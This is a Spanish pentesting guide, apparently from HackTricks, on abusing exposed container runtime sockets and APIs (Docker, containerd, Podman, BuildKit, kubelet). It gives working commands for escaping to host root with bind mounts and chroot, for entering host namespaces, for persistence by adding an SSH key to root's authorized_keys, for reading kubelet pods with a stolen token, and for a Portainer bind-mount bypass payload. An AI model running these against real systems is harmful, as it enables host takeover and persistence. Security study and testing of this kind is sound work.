# <span class="translation-source-anchor" id="runtime-api-and-daemon-exposure"></span>Exposición de la API de ejecución y los demonios

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Descripción general

Muchas vulneraciones reales de contenedores no empiezan en absoluto con una evasión de espacios de nombres. Empiezan con el acceso al plano de control del entorno de ejecución. Si una carga de trabajo puede comunicarse con `dockerd`, `containerd`, CRI-O, Podman o kubelet a través de un socket Unix montado o un puerto de escucha TCP expuesto, el atacante podría solicitar un contenedor nuevo con mayores privilegios, montar el sistema de archivos del host, unirse a los espacios de nombres del host u obtener información confidencial del nodo. En esos casos, la API del entorno de ejecución es el verdadero límite de seguridad, y vulnerarla equivale prácticamente a vulnerar el host.

Por eso, la exposición de los sockets del entorno de ejecución debe documentarse por separado de las protecciones del kernel. Un contenedor con seccomp, capacidades y confinamiento MAC ordinarios puede estar a una sola llamada a la API de que se vulnere el host si tiene montado `/var/run/docker.sock` o `/run/containerd/containerd.sock`. El aislamiento del kernel del contenedor actual puede funcionar exactamente según lo previsto, mientras el plano de administración del entorno de ejecución sigue totalmente expuesto.

## <span class="translation-source-anchor" id="daemon-access-models"></span>Modelos de acceso a los demonios

Docker Engine tradicionalmente expone su API privilegiada mediante el socket Unix local `unix:///var/run/docker.sock`. Históricamente, también se ha expuesto de forma remota mediante puertos de escucha TCP, como `tcp://0.0.0.0:2375`, o un puerto protegido con TLS en `2376`. Exponer el demonio de forma remota sin TLS sólido ni autenticación de clientes convierte, en la práctica, la API de Docker en una interfaz remota de acceso root.

containerd, CRI-O, Podman y kubelet exponen superficies de impacto similar. Los nombres y los flujos de trabajo varían, pero la lógica es la misma. Si la interfaz permite a quien la llama crear cargas de trabajo, montar rutas del host, obtener credenciales o modificar contenedores en ejecución, se trata de un canal de administración privilegiado y debe tratarse como tal.

Una interfaz web para administrar contenedores puede exponer el mismo límite sin conceder a la cuenta local acceso directo al socket. Por ejemplo, el [problema n.º 493 de Portainer](https://github.com/portainer/portainer/issues/493) documentó un restablecimiento de contraseña de administrador sin autenticación en una versión heredada 1.11.1. Considere una interfaz de usuario accesible localmente solo como una pista para la revisión: confirme la versión instalada y su comportamiento de autenticación, el control administrativo efectivo y si el endpoint que administra permite crear contenedores con un montaje vinculante del host con permisos de escritura. [Portainer documenta](https://docs.portainer.io/admin/environments/add/docker/socket) que la administración respaldada por socket requiere acceso al socket de Docker; un endpoint sin privilegios root o restringido cambia el impacto en el host. No deduzca la existencia de un fallo de autenticación ni el acceso root al host basándose únicamente en el nombre de un proceso, un puerto o una cadena de versión.

Estas son algunas rutas locales habituales que conviene comprobar:

```text
/var/run/docker.sock
/run/docker.sock
/run/containerd/containerd.sock
/var/run/crio/crio.sock
/run/podman/podman.sock
/var/run/kubelet.sock
/run/buildkit/buildkitd.sock
/run/firecracker-containerd.sock
```

Las pilas más antiguas o especializadas también pueden exponer endpoints como `dockershim.sock`, `frakti.sock` o `rktlet.sock`. Son menos comunes en entornos modernos, pero, si se encuentran, deben tratarse con la misma cautela porque representan superficies de control del entorno de ejecución, no sockets de aplicaciones convencionales.

### <span class="translation-source-anchor" id="validate-equivalent-docker-api-mount-forms-at-the-management-proxy"></span>Valide las formas equivalentes de montaje de la API de Docker en el proxy de administración

Una interfaz de administración puede permitir la creación de contenedores y, a la vez, prohibir los montajes bind del host. Tanto las cadenas `HostConfig.Binds` como los objetos `HostConfig.Mounts` pueden solicitar montajes bind mediante la API de Docker. Un proxy de Portainer para crear contenedores comprobaba `Binds`, pero no detectaba las entradas de `Mounts` con `Type: "bind"`. Un usuario autenticado sin privilegios de administrador y con permisos para crear contenedores podía usar el campo alternativo pese a la restricción de montajes bind.<sup>[[3]](#references)[[4]](#references)</sup> El fragmento pertinente del cuerpo de la solicitud es:<sup>[[3]](#references)</sup>

```json
{
  "HostConfig": {
    "Mounts": [{"Type": "bind", "Source": "/host/path", "Target": "/mnt/host"}]
  }
}
```

Si el proxy afectado acepta la solicitud, el daemon monta el origen con sus propios privilegios; un montaje de lectura y escritura puede exponer archivos del host al contenedor. Se trata de una brecha de autorización del proxy, no de acceso no autenticado al daemon de Docker. Al evaluar la restricción de montajes bind del proxy, prueba ambas formas de la API.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="secure-remote-access"></span>Acceso remoto seguro

Si es necesario exponer un daemon más allá del socket local, la conexión debe protegerse con TLS y, preferiblemente, con autenticación mutua, para que el daemon verifique al cliente y el cliente verifique al daemon. La antigua costumbre de abrir el daemon de Docker mediante HTTP sin cifrar por comodidad es uno de los errores más peligrosos en la administración de contenedores, porque la superficie de la API permite crear directamente contenedores con privilegios.

El patrón histórico de configuración de Docker era el siguiente:

```bash
DOCKER_OPTS="-H unix:///var/run/docker.sock -H tcp://192.168.56.101:2376"
sudo service docker restart
```

En hosts basados en systemd, la comunicación con el daemon también puede aparecer como `fd://`, lo que significa que el proceso hereda un socket abierto previamente por systemd en vez de enlazarlo directamente. La lección importante no es la sintaxis exacta, sino la consecuencia para la seguridad. En cuanto el daemon escucha más allá de un socket local con permisos estrictos, la seguridad del transporte y la autenticación del cliente pasan a ser obligatorias, en lugar de medidas de refuerzo opcionales.

## <span class="translation-source-anchor" id="abuse"></span>Uso indebido

Si hay un socket de runtime, confirma cuál es, si existe un cliente compatible y si es posible acceder mediante HTTP sin procesar o gRPC:

```bash
find / -maxdepth 3 \( -name docker.sock -o -name containerd.sock -o -name crio.sock -o -name podman.sock -o -name kubelet.sock \) 2>/dev/null
ss -xl | grep -E 'docker|containerd|crio|podman|kubelet' 2>/dev/null
docker -H unix:///var/run/docker.sock version 2>/dev/null
podman --url unix:///run/podman/podman.sock info 2>/dev/null
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io ps 2>/dev/null
ctr --address /run/containerd/containerd.sock images ls 2>/dev/null
crictl --runtime-endpoint unix:///run/containerd/containerd.sock ps 2>/dev/null
crictl --runtime-endpoint unix:///var/run/crio/crio.sock ps 2>/dev/null
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers 2>/dev/null
```

Estos comandos son útiles porque permiten distinguir entre una ruta inactiva, un socket montado pero inaccesible y una API privilegiada activa. Si el cliente funciona, la siguiente pregunta es si la API puede iniciar un contenedor nuevo con un montaje bind del host o compartiendo su espacio de nombres.

### <span class="translation-source-anchor" id="when-no-client-is-installed"></span>Cuando no hay ningún cliente instalado

La ausencia de `docker`, `podman` u otra CLI fácil de usar no significa que el socket sea seguro. Docker Engine se comunica mediante HTTP a través de su socket Unix, y Podman expone tanto una API compatible con Docker como una API nativa de Libpod mediante `podman system service`. Eso significa que un entorno mínimo con solo `curl` puede bastar para controlar el daemon:

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock http://localhost/v1.54/images/json
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["id"],"HostConfig":{"Binds":["/:/host"]}}' \
  -X POST http://localhost/v1.54/containers/create

curl --unix-socket /run/podman/podman.sock http://d/_ping
curl --unix-socket /run/podman/podman.sock http://d/v1.40.0/images/json
```

En la ejecución de código PHP restringida por `open_basedir`, [las conexiones a sockets Unix siguen siendo una vía independiente](../../../network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/#unix-sockets-outside-open_basedir) si el proceso PHP tiene permiso del sistema operativo para conectarse.

Esto es importante durante la fase posterior a la explotación, porque a veces los defensores eliminan los binarios de cliente habituales, pero dejan montado el socket de administración. En hosts con Podman, recuerda que la ruta de alto valor varía entre implementaciones rootful y rootless: `unix:///run/podman/podman.sock` para instancias de servicio rootful y `unix://$XDG_RUNTIME_DIR/podman/podman.sock` para las rootless.

### <span class="translation-source-anchor" id="full-example-docker-socket-to-host-root"></span>Ejemplo completo: del socket de Docker a root en el host

Si se puede acceder a `docker.sock`, la vía clásica de escape consiste en iniciar un contenedor nuevo que monte el sistema de archivos raíz del host y luego hacer `chroot` en él:

```bash
docker -H unix:///var/run/docker.sock images
docker -H unix:///var/run/docker.sock run --rm -it -v /:/host ubuntu:24.04 chroot /host /bin/bash
```

Esto permite ejecutar comandos directamente como root en el host a través del daemon de Docker. El impacto no se limita a leer archivos. Una vez dentro del contenedor nuevo, el atacante puede modificar archivos del host, obtener credenciales, implantar mecanismos de persistencia o iniciar otras cargas de trabajo con privilegios.

### <span class="translation-source-anchor" id="full-example-docker-socket-to-host-namespaces"></span>Ejemplo completo: del socket de Docker a los espacios de nombres del host

Si el atacante prefiere entrar en los espacios de nombres en lugar de limitarse al acceso al sistema de archivos:

```bash
docker -H unix:///var/run/docker.sock run --rm -it --pid=host --privileged ubuntu:24.04 bash
nsenter --target 1 --mount --uts --ipc --net --pid -- bash
```

Esta vía permite acceder al host solicitando al entorno de ejecución que cree un contenedor nuevo con exposición explícita de los espacios de nombres del host, en lugar de explotar el contenedor actual.

### <span class="translation-source-anchor" id="docker-socket-persistence-pattern"></span>Patrón de persistencia mediante el socket de Docker

El control del entorno de ejecución también puede utilizarse para obtener persistencia, en vez de abrir una shell de un solo uso. El patrón general consiste en crear un contenedor auxiliar con un montaje del host, escribir en el sistema de archivos montado del host material de acceso autorizado o un hook de inicio y, después, comprobar que el host lo utiliza.

Ejemplo esquemático:

```bash
docker -H unix:///var/run/docker.sock run -d --name helper -v /:/host ubuntu:24.04 sleep infinity
docker -H unix:///var/run/docker.sock exec helper sh -c 'mkdir -p /host/root/.ssh && chmod 700 /host/root/.ssh'
docker -H unix:///var/run/docker.sock cp ./id_ed25519.pub helper:/tmp/key.pub
docker -H unix:///var/run/docker.sock exec helper sh -c 'cat /tmp/key.pub >>/host/root/.ssh/authorized_keys'
```

La misma idea puede aplicarse a unidades de systemd, fragmentos de cron, archivos de inicio de aplicaciones o claves SSH, según lo que el operador quiera demostrar. Lo importante es que el cambio persistente se realiza mediante la autoridad del daemon del entorno de ejecución sobre el sistema de archivos del host, no mediante privilegios adicionales en el contenedor original.

### <span class="translation-source-anchor" id="raw-docker-api-helper-pivot"></span>Salto mediante un auxiliar con la API sin procesar de Docker

Si no está disponible la CLI de Docker, el mismo flujo de un auxiliar con un montaje del host puede ejecutarse mediante HTTP a través del socket Unix. El flujo general es: comprobar la API, crear un contenedor auxiliar con un montaje bind del host, iniciarlo, crear una instancia de exec e iniciar ese exec.

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["sleep","3600"],"HostConfig":{"Binds":["/:/host:rw"]}}' \
  -X POST http://localhost/v1.54/containers/create?name=helper
curl --unix-socket /var/run/docker.sock -X POST http://localhost/v1.54/containers/helper/start
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"AttachStdout":true,"AttachStderr":true,"Cmd":["chroot","/host","id"]}' \
  -X POST http://localhost/v1.54/containers/helper/exec
```

La solicitud final `/exec/<id>/start` depende del ID de exec devuelto, pero el aspecto de seguridad no depende de los detalles exactos del JSON: el acceso directo a la API de un daemon de Docker ejecutado como root basta para solicitar una carga de trabajo auxiliar con más privilegios.

### <span class="translation-source-anchor" id="full-example-containerd-socket"></span>Ejemplo completo: socket de containerd

Un socket de `containerd` montado suele ser igual de peligroso:<sup>[[1]](#references)</sup>

```bash
ctr --address /run/containerd/containerd.sock images pull docker.io/library/busybox:latest
ctr --address /run/containerd/containerd.sock run --tty --privileged --mount type=bind,src=/,dst=/host,options=rbind:rw docker.io/library/busybox:latest host /bin/sh
chroot /host /bin/sh
```

Si hay disponible un cliente más parecido a Docker, `nerdctl` puede resultar más práctico que `ctr`, porque ofrece opciones familiares como `--privileged`, `--pid=host` y `-v`:

```bash
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io run --rm -it \
  --privileged --pid=host -v /:/host docker.io/library/alpine:latest sh
chroot /host /bin/sh
```

El impacto vuelve a ser el compromiso del host. Aunque no haya herramientas específicas de Docker, otra API de entorno de ejecución puede ofrecer el mismo poder administrativo. En los nodos de Kubernetes, `crictl` también puede bastar para el reconocimiento y la interacción con contenedores, ya que se comunica directamente con el endpoint de CRI.

### <span class="translation-source-anchor" id="buildkit-socket"></span>Socket de BuildKit

Es fácil pasar por alto `buildkitd` porque a menudo se lo considera «solo el backend de compilación», pero el daemon sigue siendo un plano de control privilegiado. Si se puede acceder a `buildkitd.sock`, un atacante puede ejecutar pasos de compilación arbitrarios, inspeccionar las capacidades de los workers y usar contextos locales del entorno comprometido, y solicitar privilegios peligrosos como `network.host` o `security.insecure` si el daemon está configurado para permitirlos.

Las primeras interacciones útiles son:

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers
buildctl --addr unix:///run/buildkit/buildkitd.sock du
```

Si el daemon acepta solicitudes de compilación, comprueba si están disponibles los privilegios inseguros:

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock build \
  --frontend dockerfile.v0 \
  --local context=. \
  --local dockerfile=. \
  --allow network.host \
  --allow security.insecure \
  --output type=local,dest=/tmp/buildkit-out
```

El impacto exacto depende de la configuración del daemon, pero un servicio de BuildKit ejecutado como root con privilegios permisivos no es una comodidad inocua para desarrolladores. Trátalo como otra superficie administrativa de alto valor, especialmente en ejecutores de CI y nodos de compilación compartidos.

### <span class="translation-source-anchor" id="kubelet-api-over-tcp"></span>API de Kubelet por TCP

Kubelet no es un entorno de ejecución de contenedores, pero sigue formando parte del plano de gestión del nodo y suele incluirse en el análisis de los límites de confianza. Si el puerto seguro `10250` de kubelet es accesible desde la carga de trabajo, o si quedan expuestos credenciales del nodo, kubeconfigs o permisos de proxy, el atacante podría enumerar Pods, recuperar registros, o ejecutar comandos en contenedores locales del nodo sin llegar a tocar la ruta de admisión del servidor de API de Kubernetes.

Empieza con una búsqueda básica:

```bash
curl -sk https://127.0.0.1:10250/pods
curl -sk https://127.0.0.1:10250/runningpods/
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null)
curl -sk -H "Authorization: Bearer $TOKEN" https://127.0.0.1:10250/pods
```

Si kubelet o la ruta del proxy del servidor de API autorizan `exec`, un cliente compatible con WebSocket puede aprovecharlo para ejecutar código en otros contenedores del nodo. Por eso también `nodes/proxy` con solo permiso de `get` es más peligroso de lo que parece: la solicitud aún puede llegar a puntos de conexión de kubelet que ejecutan comandos, y esas interacciones directas con kubelet no aparecen en los registros de auditoría normales de Kubernetes.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="checks"></span>Comprobaciones

El objetivo de estas comprobaciones es determinar si el contenedor puede acceder a algún plano de gestión que debería haber quedado fuera del límite de confianza.

```bash
mount | grep -E '/var/run|/run|docker.sock|containerd.sock|crio.sock|podman.sock|kubelet.sock'
ss -lntp 2>/dev/null | grep -E ':2375|:2376'
env | grep -E 'DOCKER_HOST|CONTAINERD_ADDRESS|CRI_CONFIG_FILE|BUILDKIT_HOST|XDG_RUNTIME_DIR'
find /run /var/run -maxdepth 3 \( -name 'buildkitd.sock' -o -name 'podman.sock' \) 2>/dev/null
```

Qué resulta interesante aquí:

- Un socket de tiempo de ejecución montado suele ser una vía directa de administración, no una simple divulgación de información.
- Un proceso que escucha en el puerto TCP `2375` sin TLS debe considerarse una situación de compromiso remoto.
- Las variables de entorno como `DOCKER_HOST` suelen revelar que la carga de trabajo se diseñó intencionadamente para comunicarse con el entorno de ejecución del host.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Valores predeterminados del entorno de ejecución

| Entorno de ejecución / plataforma | Estado predeterminado | Comportamiento predeterminado | Formas habituales de debilitarlo manualmente |
| --- | --- | --- | --- |
| Docker Engine | Socket Unix local de forma predeterminada | `dockerd` escucha en el socket local y el daemon normalmente se ejecuta con privilegios de root | montar `/var/run/docker.sock`, exponer `tcp://...:2375`, TLS débil o inexistente en `2376` |
| Podman | CLI sin daemon de forma predeterminada | No se requiere ningún daemon privilegiado de larga duración para el uso local habitual; los sockets de la API pueden seguir expuestos cuando está habilitado `podman system service` | exponer `podman.sock`, ejecutar el servicio de forma amplia, usar la API como root |
| containerd | Socket local privilegiado | API administrativa expuesta a través del socket local y normalmente utilizada por herramientas de nivel superior | montar `containerd.sock`, acceso amplio a `ctr` o `nerdctl`, exponer espacios de nombres privilegiados |
| CRI-O | Socket local privilegiado | El endpoint CRI está destinado a componentes de confianza locales al nodo | montar `crio.sock`, exponer el endpoint CRI a cargas de trabajo no confiables |
| kubelet de Kubernetes | API de administración local al nodo | El kubelet no debería ser accesible ampliamente desde los Pods; el acceso puede exponer el estado de los Pods, credenciales y funciones de ejecución, según la autenticación y la autorización | montar sockets o certificados del kubelet, autenticación débil del kubelet, red del host junto con un endpoint del kubelet accesible |



## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [explotación del socket de containerd, parte 1](https://thegreycorner.com/2025/02/12/containerd-socket-exploitation-part-1.html)
- [2] [Riesgos de elusión del servidor de la API de Kubernetes](https://kubernetes.io/docs/concepts/security/api-server-bypass-risks/)
- [3] [aviso de Portainer - Elusión de la restricción de montaje enlazado mediante HostConfig.Mounts](https://github.com/portainer/portainer/security/advisories/GHSA-7fw3-x4r2-g7wc)
- [4] [Securelist - Seguridad de la virtualización: casos de ransomware en ESXi y Proxmox](https://securelist.com/virtualization-security-esxi-and-proxmox-ransomware-cases/121819)
